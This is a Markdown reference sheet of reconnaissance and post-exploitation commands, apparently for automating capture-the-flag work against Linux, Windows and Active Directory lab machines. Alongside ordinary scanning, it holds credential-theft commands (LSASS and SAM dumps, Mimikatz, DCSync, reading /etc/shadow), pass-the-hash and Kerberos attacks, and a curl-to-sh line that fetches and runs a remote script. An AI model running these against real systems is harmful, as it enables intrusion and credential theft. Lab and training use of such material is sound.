# CTF Recon Automation Context

> Reference guide for automated reconnaissance in CTF environments.
> Organized by target type: Linux, Windows, and Active Directory.

---

## Table of Contents

1. [Initial Reconnaissance (All Targets)](#initial-reconnaissance-all-targets)
2. [Linux Machine Recon](#linux-machine-recon)
3. [Windows Machine Recon](#windows-machine-recon)
4. [Active Directory Recon](#active-directory-recon)
5. [Web Application Recon](#web-application-recon)
6. [Post-Exploitation Recon](#post-exploitation-recon)
7. [Tools Reference](#tools-reference)

---

## Initial Reconnaissance (All Targets)

### Phase 1: Host Discovery & Port Scanning

```bash
# Quick TCP scan - top 1000 ports
nmap -sC -sV -oA nmap/initial $TARGET

# Full TCP port scan
nmap -p- -sS --min-rate 5000 -oA nmap/alltcp $TARGET

# UDP scan (top 20 ports)
sudo nmap -sU --top-ports 20 -oA nmap/udp $TARGET

# Targeted scan on discovered ports
nmap -sC -sV -p $PORTS -oA nmap/targeted $TARGET
```

### Phase 2: Service Identification

| Port | Service | Next Steps |
|------|---------|------------|
| 21 | FTP | Check anonymous login, version exploits |
| 22 | SSH | Banner grab, user enumeration (if vulnerable) |
| 23 | Telnet | Clear-text credentials, banner info |
| 25 | SMTP | User enumeration (VRFY/EXPN), relay testing |
| 53 | DNS | Zone transfer, subdomain enumeration |
| 80/443 | HTTP/S | Web recon (see Web Application section) |
| 110/143 | POP3/IMAP | Mail enumeration |
| 139/445 | SMB | Share enumeration, null sessions |
| 389/636 | LDAP | AD enumeration (see AD section) |
| 1433 | MSSQL | Default creds, xp_cmdshell |
| 3306 | MySQL | Default creds, UDF exploitation |
| 3389 | RDP | BlueKeep, credential spraying |
| 5432 | PostgreSQL | Default creds, file read/write |
| 5985/5986 | WinRM | PowerShell remoting |

---

## Linux Machine Recon

### Service-Specific Enumeration

#### SSH (Port 22)
```bash
# Banner grabbing
nc -nv $TARGET 22

# SSH audit
ssh-audit $TARGET

# Check for user enumeration vulnerability (CVE-2018-15473)
python3 ssh-username-enum.py -u users.txt $TARGET
```

#### FTP (Port 21)
```bash
# Check anonymous login
ftp $TARGET
# > anonymous / anonymous@

# Nmap FTP scripts
nmap --script=ftp-anon,ftp-bounce,ftp-libopie,ftp-proftpd-backdoor,ftp-vsftpd-backdoor,ftp-vuln-cve2010-4221 -p 21 $TARGET
```

#### NFS (Port 2049)
```bash
# Show NFS exports
showmount -e $TARGET

# Mount NFS share
mkdir /mnt/nfs
mount -t nfs $TARGET:/share /mnt/nfs -o nolock

# List all NFS info
nmap --script=nfs-ls,nfs-showmount,nfs-statfs -p 2049 $TARGET
```

#### SMTP (Port 25)
```bash
# User enumeration via VRFY
smtp-user-enum -M VRFY -U users.txt -t $TARGET

# User enumeration via RCPT
smtp-user-enum -M RCPT -U users.txt -t $TARGET
```

#### DNS (Port 53)
```bash
# Zone transfer attempt
dig axfr @$TARGET $DOMAIN
host -l $DOMAIN $TARGET

# DNS enumeration
dnsenum --dnsserver $TARGET $DOMAIN
dnsrecon -d $DOMAIN -n $TARGET
```

### Linux Privilege Escalation Recon

```bash
# System information
uname -a
cat /etc/os-release
hostname

# Current user context
id
whoami
groups

# SUDO permissions
sudo -l

# SUID binaries
find / -perm -4000 -type f 2>/dev/null

# SGID binaries
find / -perm -2000 -type f 2>/dev/null

# Capabilities
getcap -r / 2>/dev/null

# Writable directories
find / -writable -type d 2>/dev/null

# Cron jobs
cat /etc/crontab
ls -la /etc/cron.*
crontab -l

# Processes running as root
ps aux | grep root

# Network connections
netstat -tulpn
ss -tulpn

# Interesting files
cat /etc/passwd
cat /etc/shadow 2>/dev/null
cat /etc/hosts
ls -la /home
ls -la /opt
ls -la /var/www

# SSH keys
find / -name "id_rsa" 2>/dev/null
find / -name "authorized_keys" 2>/dev/null

# Config files with credentials
grep -r "password" /etc 2>/dev/null
grep -r "pass" /var/www 2>/dev/null
```

#### Automated Linux Enumeration
```bash
# LinPEAS
curl -L https://github.com/carlospolop/PEASS-ng/releases/latest/download/linpeas.sh | sh

# LinEnum
./LinEnum.sh -t

# Linux Smart Enumeration
./lse.sh -l 1

# pspy (process monitoring)
./pspy64
```

---

## Windows Machine Recon

### Service-Specific Enumeration

#### SMB (Port 445)
```bash
# Null session enumeration
smbclient -N -L //$TARGET
smbmap -H $TARGET
smbmap -H $TARGET -u '' -p ''
crackmapexec smb $TARGET -u '' -p '' --shares

# With credentials
smbmap -H $TARGET -u $USER -p $PASS
smbclient //$TARGET/share -U $USER%$PASS

# Enumerate users via RID cycling
crackmapexec smb $TARGET -u '' -p '' --rid-brute

# Enum4linux
enum4linux -a $TARGET
enum4linux-ng -A $TARGET
```

#### RPC (Port 135/593)
```bash
# RPC enumeration
rpcclient -U "" -N $TARGET
# > enumdomusers
# > enumdomgroups
# > queryuser 0x1f4
```

#### WinRM (Port 5985/5986)
```bash
# Test WinRM access
crackmapexec winrm $TARGET -u $USER -p $PASS

# Evil-WinRM shell
evil-winrm -i $TARGET -u $USER -p $PASS
```

#### MSSQL (Port 1433)
```bash
# Connect with credentials
impacket-mssqlclient $USER:$PASS@$TARGET -windows-auth

# Nmap scripts
nmap --script ms-sql-info,ms-sql-empty-password,ms-sql-xp-cmdshell,ms-sql-config -p 1433 $TARGET
```

#### RDP (Port 3389)
```bash
# Check for vulnerabilities
nmap --script rdp-ntlm-info,rdp-enum-encryption -p 3389 $TARGET

# RDP connection
xfreerdp /v:$TARGET /u:$USER /p:$PASS
rdesktop $TARGET
```

### Windows Privilege Escalation Recon

```powershell
# System information
systeminfo
hostname
whoami /all

# Network configuration
ipconfig /all
route print
netstat -ano

# Users and groups
net user
net localgroup
net localgroup administrators

# Running processes
tasklist /v
Get-Process

# Services
sc query
Get-Service
wmic service get name,pathname,startmode

# Scheduled tasks
schtasks /query /fo LIST /v

# Installed software
wmic product get name,version
Get-ItemProperty "HKLM:\Software\Microsoft\Windows\CurrentVersion\Uninstall\*"

# Check for unquoted service paths
wmic service get name,displayname,pathname,startmode | findstr /i "auto" | findstr /i /v "c:\windows\\"

# AlwaysInstallElevated check
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated

# Stored credentials
cmdkey /list
dir C:\Users\*\AppData\Local\Microsoft\Credentials\*
dir C:\Users\*\AppData\Roaming\Microsoft\Credentials\*

# SAM/SYSTEM backup files
dir C:\Windows\Repair\
dir C:\Windows\System32\config\RegBack\

# PowerShell history
type C:\Users\*\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
```

#### Automated Windows Enumeration
```powershell
# WinPEAS
.\winPEASany.exe

# PowerUp
Import-Module .\PowerUp.ps1
Invoke-AllChecks

# Seatbelt
.\Seatbelt.exe -group=all

# SharpUp
.\SharpUp.exe
```

---

## Active Directory Recon

### Domain Enumeration

#### Without Credentials
```bash
# Enumerate domain via LDAP
ldapsearch -x -H ldap://$DC -b "dc=domain,dc=local"

# Get domain info via SMB
crackmapexec smb $DC

# Kerberos user enumeration
kerbrute userenum -d $DOMAIN --dc $DC users.txt

# AS-REP Roasting (no pre-auth users)
GetNPUsers.py $DOMAIN/ -dc-ip $DC -usersfile users.txt -format hashcat -outputfile asrep.txt
```

#### With Credentials
```bash
# LDAP domain dump
ldapdomaindump -u "$DOMAIN\\$USER" -p $PASS $DC

# BloodHound data collection
bloodhound-python -d $DOMAIN -u $USER -p $PASS -c all -ns $DC

# Enumerate domain users
crackmapexec smb $DC -u $USER -p $PASS --users
GetADUsers.py -all $DOMAIN/$USER:$PASS -dc-ip $DC

# Enumerate domain groups
crackmapexec smb $DC -u $USER -p $PASS --groups

# Enumerate shares across domain
crackmapexec smb $SUBNET/24 -u $USER -p $PASS --shares

# Find delegation
findDelegation.py $DOMAIN/$USER:$PASS -dc-ip $DC
```

### Kerberos Attacks

```bash
# Kerberoasting
GetUserSPNs.py $DOMAIN/$USER:$PASS -dc-ip $DC -request -outputfile kerberoast.txt

# AS-REP Roasting
GetNPUsers.py $DOMAIN/$USER:$PASS -dc-ip $DC -request -format hashcat

# Password spraying
crackmapexec smb $DC -u users.txt -p $PASS --continue-on-success
kerbrute passwordspray -d $DOMAIN --dc $DC users.txt $PASS
```

### From Windows (Domain-Joined)

```powershell
# PowerView enumeration
Import-Module .\PowerView.ps1

# Domain info
Get-Domain
Get-DomainController

# Users
Get-DomainUser | select samaccountname, description
Get-DomainUser -SPN  # Kerberoastable users
Get-DomainUser -PreauthNotRequired  # AS-REP roastable

# Groups
Get-DomainGroup | select samaccountname
Get-DomainGroupMember "Domain Admins"

# Computers
Get-DomainComputer | select dnshostname, operatingsystem

# GPO
Get-DomainGPO | select displayname, gpcfilesyspath

# ACLs
Find-InterestingDomainAcl

# Shares
Find-DomainShare -CheckShareAccess

# Sessions
Get-NetSession -ComputerName $DC

# BloodHound collection (SharpHound)
.\SharpHound.exe -c all
```

### Lateral Movement Checks

```bash
# Check admin access across network
crackmapexec smb $SUBNET/24 -u $USER -p $PASS

# Check WinRM access
crackmapexec winrm $SUBNET/24 -u $USER -p $PASS

# Pass-the-Hash
crackmapexec smb $TARGET -u $USER -H $HASH
psexec.py -hashes :$HASH $DOMAIN/$USER@$TARGET

# Pass-the-Ticket
export KRB5CCNAME=/path/to/ticket.ccache
psexec.py -k -no-pass $DOMAIN/$USER@$TARGET
```

### Trust Enumeration

```powershell
# Domain trusts
Get-DomainTrust
nltest /domain_trusts

# Forest trusts
Get-ForestTrust

# Foreign group members
Get-DomainForeignGroupMember
```

---

## Web Application Recon

### Directory & File Enumeration

```bash
# Gobuster directory scan
gobuster dir -u http://$TARGET -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -o gobuster.txt

# With extensions
gobuster dir -u http://$TARGET -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x php,html,txt,bak -o gobuster.txt

# VHOST enumeration
gobuster vhost -u http://$TARGET -w /usr/share/wordlists/seclists/Discovery/DNS/subdomains-top1million-5000.txt

# Feroxbuster (recursive)
feroxbuster -u http://$TARGET -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -o ferox.txt

# Ffuf
ffuf -u http://$TARGET/FUZZ -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -o ffuf.json
```

### Technology Fingerprinting

```bash
# WhatWeb
whatweb http://$TARGET

# Wappalyzer (browser extension)

# Nikto
nikto -h http://$TARGET

# Check headers
curl -I http://$TARGET
```

### Subdomain Enumeration

```bash
# Subfinder
subfinder -d $DOMAIN -o subdomains.txt

# Amass
amass enum -d $DOMAIN -o amass.txt

# DNS brute force
gobuster dns -d $DOMAIN -w /usr/share/wordlists/seclists/Discovery/DNS/subdomains-top1million-5000.txt
```

### CMS-Specific

```bash
# WordPress
wpscan --url http://$TARGET -e ap,at,u

# Joomla
joomscan -u http://$TARGET

# Drupal
droopescan scan drupal -u http://$TARGET
```

### API Enumeration

```bash
# Common API endpoints
gobuster dir -u http://$TARGET/api -w /usr/share/wordlists/seclists/Discovery/Web-Content/api/api-endpoints.txt

# Check for Swagger/OpenAPI
curl http://$TARGET/swagger.json
curl http://$TARGET/api-docs
curl http://$TARGET/openapi.json
```

---

## Post-Exploitation Recon

### Credential Harvesting

#### Linux
```bash
# Check for credentials in common locations
grep -r "password" /var/www 2>/dev/null
grep -r "password" /opt 2>/dev/null
cat /var/www/*/wp-config.php 2>/dev/null
cat /var/www/*/.env 2>/dev/null

# Database credentials
cat /etc/mysql/debian.cnf
cat /etc/postgresql/*/main/pg_hba.conf

# History files
cat /home/*/.bash_history
cat /root/.bash_history
cat /home/*/.mysql_history
```

#### Windows
```powershell
# SAM dump (requires SYSTEM)
reg save HKLM\SAM sam.save
reg save HKLM\SYSTEM system.save
# Then: secretsdump.py -sam sam.save -system system.save LOCAL

# LSASS dump
procdump.exe -ma lsass.exe lsass.dmp
# Then: pypykatz lsa minidump lsass.dmp

# Mimikatz
mimikatz.exe "privilege::debug" "sekurlsa::logonpasswords" "exit"

# DPAPI
mimikatz.exe "dpapi::masterkey /in:masterkey" "dpapi::cred /in:credential"
```

#### Active Directory
```bash
# DCSync (requires Replication rights)
secretsdump.py $DOMAIN/$USER:$PASS@$DC

# NTDS.dit extraction
secretsdump.py -ntds ntds.dit -system SYSTEM LOCAL
```

---

## Tools Reference

### Installation Commands

```bash
# Core tools (Kali/Parrot)
sudo apt update
sudo apt install nmap gobuster smbclient smbmap enum4linux bloodhound neo4j

# Impacket
pip3 install impacket

# CrackMapExec
pip3 install crackmapexec

# Kerbrute
go install github.com/ropnop/kerbrute@latest

# BloodHound Python
pip3 install bloodhound

# Evil-WinRM
gem install evil-winrm
```

### Wordlists

| Purpose | Path |
|---------|------|
| Directory brute | `/usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt` |
| Subdomains | `/usr/share/wordlists/seclists/Discovery/DNS/subdomains-top1million-5000.txt` |
| Users | `/usr/share/wordlists/seclists/Usernames/Names/names.txt` |
| Passwords | `/usr/share/wordlists/rockyou.txt` |
| Web files | `/usr/share/wordlists/seclists/Discovery/Web-Content/common.txt` |

### Quick Reference

| Task | Command |
|------|---------|
| Quick scan | `nmap -sC -sV $TARGET` |
| Full port scan | `nmap -p- --min-rate 5000 $TARGET` |
| SMB shares | `smbmap -H $TARGET` |
| Web dirs | `gobuster dir -u http://$TARGET -w wordlist.txt` |
| Kerberoast | `GetUserSPNs.py $DOMAIN/$USER:$PASS -dc-ip $DC -request` |
| BloodHound | `bloodhound-python -d $DOMAIN -u $USER -p $PASS -c all -ns $DC` |
| Pass-the-Hash | `psexec.py -hashes :$HASH $DOMAIN/$USER@$TARGET` |
| WinRM shell | `evil-winrm -i $TARGET -u $USER -p $PASS` |

---

## Environment Variables Template

```bash
# Target configuration
export TARGET="10.10.10.x"
export DOMAIN="domain.local"
export DC="10.10.10.x"
export USER="username"
export PASS="password"
export HASH="aad3b435b51404eeaad3b435b51404ee:hash"

# Wordlists
export WORDLIST_DIR="/usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt"
export WORDLIST_DNS="/usr/share/wordlists/seclists/Discovery/DNS/subdomains-top1million-5000.txt"
export WORDLIST_USERS="/usr/share/wordlists/seclists/Usernames/Names/names.txt"
```

---

## Automation Workflow

### Phase 1: Initial Recon
1. Set environment variables
2. Run nmap quick scan
3. Run nmap full port scan (background)
4. Identify target OS (Linux/Windows)

### Phase 2: Service Enumeration
1. Enumerate discovered services based on OS
2. Check for low-hanging fruit (anonymous access, default creds)
3. Web application recon if HTTP(S) present

### Phase 3: Credential Gathering
1. Check for exposed credentials
2. Attempt password attacks if applicable
3. Kerberos attacks for AD environments

### Phase 4: Initial Access
1. Exploit identified vulnerabilities
2. Gain foothold on target

### Phase 5: Privilege Escalation
1. Run enumeration scripts (LinPEAS/WinPEAS)
2. Check for quick wins (sudo, SUID, services)
3. Escalate to root/SYSTEM

### Phase 6: Post-Exploitation
1. Credential harvesting
2. Lateral movement (AD environments)
3. Flag capture

---

*Generated for CTF automation - based on 0xdf writeups and standard methodology*
